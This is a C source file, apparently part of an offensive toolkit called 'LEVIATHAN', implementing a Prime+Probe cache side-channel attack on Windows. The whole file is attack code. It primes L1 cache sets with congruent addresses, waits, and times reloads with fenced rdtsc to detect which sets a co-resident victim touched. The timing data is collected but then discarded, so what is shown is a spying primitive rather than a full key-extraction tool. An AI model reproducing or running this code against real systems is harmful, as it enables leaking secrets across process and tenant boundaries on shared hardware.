/*
 * LEVIATHAN — PRIME+PROBE CACHE ATTACK
 * Fills a victim's cache set (the "prime" pass), waits for victim activity,
 * then re-reads our fill set (the "probe" pass). Slow reloads = victim
 * evicted our data = victim used that set.
 *
 * Unlike Flush+Reload, Prime+Probe needs no shared memory — works against
 * any co-resident victim. Conflicts the per-set cache lines via congruent
 * addresses in our own allocation.
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <string.h>

#define LV_SETS          64           /* L1 sets monitored           */
#define LV_WAYS          8           /* Intel L1 = 8-way          */
#define LV_LINE          64
#define LV_STRIDE        (LV_LINE * LV_SETS * LV_WAYS) /* forces set-conflict */
#define LV_PPS           4096

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

void ad_prime_probe(void) {
    u8 *filler = (u8 *)VirtualAlloc(NULL, LV_STRIDE * 2,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!filler) return;
    memset(filler, 0x77, LV_STRIDE * 2);

    static u32 probe[LV_SETS * (LV_PPS / LV_SETS)];
    u32 idx = 0;

    for (u32 pass = 0; pass < LV_PPS; pass++) {
        u32 set = pass % LV_SETS;

        /* PRIME: fill the set with LV_WAYS our own lines */
        for (u32 w = 0; w < LV_WAYS; w++) {
            u8 *line = filler + set * LV_LINE + w * LV_LINE * LV_SETS;
            volatile u8 v = *line;
            (void)v;
        }
        _mm_mfence();

        /* Wait window for victim activity */
        for (volatile u32 i = 0; i < 256; i++) ;

        /* PROBE: time each way. A miss means a victim partially evicted us. */
        u32 total = 0;
        for (u32 w = 0; w < LV_WAYS; w++) {
            u8 *line = filler + set * LV_LINE + w * LV_LINE * LV_SETS;
            u64 t0 = rdtsc_fenced();
            volatile u8 v = *line;
            u64 t1 = rdtsc_fenced();
            (void)v;
            total += (u32)(t1 - t0);
        }

        if (idx < sizeof(probe)/sizeof(probe[0])) probe[idx++] = total;
    }
    (void)probe;

    VirtualFree(filler, 0, MEM_RELEASE);
}
